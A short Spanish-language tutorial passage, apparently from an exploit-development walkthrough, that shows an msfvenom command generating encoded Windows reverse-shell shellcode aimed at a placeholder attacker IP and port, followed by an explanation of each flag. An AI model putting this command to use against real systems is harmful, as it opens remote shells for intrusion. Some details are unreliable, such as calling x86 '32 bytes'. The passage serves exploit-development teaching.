-------

Para crear nuestra shellcode vamos a utilizar msfvenom de la siguiente manera 

	msfvenom -p windows/shell_reverse_tcp --platform windows -a x86 -LHOST=ip LPORT=puerto -f c -e x86/shikata_ga_nai EXITFUNC=thread -b 'badchars'

 -p windows/shell_reverse_tcp <- especificamos para que sistemas es la reverse shell

-a x86 <- de 32 bytes 

-f c <- lenguaje de programación 

 EXITFUNC=thread <- para que se haga un proceso hijo y operemos en el para no tumbar el servicio

-b 'badchars' <- los badchars que no queremos que se incluyan


